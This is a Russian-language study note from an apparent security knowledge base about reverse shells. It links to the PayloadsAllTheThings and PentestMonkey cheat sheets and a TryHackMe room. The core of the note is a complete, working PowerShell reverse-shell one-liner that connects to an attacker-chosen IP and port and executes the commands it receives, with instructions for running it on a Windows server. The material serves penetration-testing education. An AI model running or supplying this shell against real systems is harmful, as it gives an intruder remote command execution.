---
title: "Оболочки"
id: note-35
created: "28.01.2026 18:51"
category: "09_Эксплуатация и оболочки"
tags:
  - иб/эксплуатация
  - shells
---

> [!info] Навигация
> [[🏠 Главная — База знаний ИБ|🏠 Главная]] · Категория: `09_Эксплуатация и оболочки` · Дата: `28.01.2026 18:51`

# Оболочки

существуют репозитории с оболочками на разных языках программирования. Один из самых известных — Payloads all the Things . Также часто используется шпаргалка PentestMonkey Reverse Shell Cheatsheet . 
https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md

https://web.archive.org/web/20200901140719/http://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet

При работе с современными серверами Windows очень часто требуется обратная оболочка PowerShell, поэтому здесь мы рассмотрим стандартную однострочную обратную оболочку PSH.
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('<ip>',<port>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

Для этого необходимо заменить "<IP>" и "<порт>" на соответствующий IP-адрес и выбранный порт. Затем их можно скопировать в оболочку cmd.exe (или использовать другой способ выполнения команд на сервере Windows, например, веб-оболочку) и запустить, получив в результате обратную оболочку:

https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/#powershell


--------------------------------------
https://tryhackme.com/room/introtoshells

## Ссылки

- [Reverse Shell Cheat Sheet - Internal All The Things](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/)
- [What the Shell?](https://tryhackme.com/room/introtoshells)
- [Reverse Shell Cheat Sheet | pentestmonkey](https://web.archive.org/web/20200901140719/http://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [PayloadsAllTheThings/Methodology and Resources/Reverse Shell Cheatsheet.md at master · swisskyrepo/PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
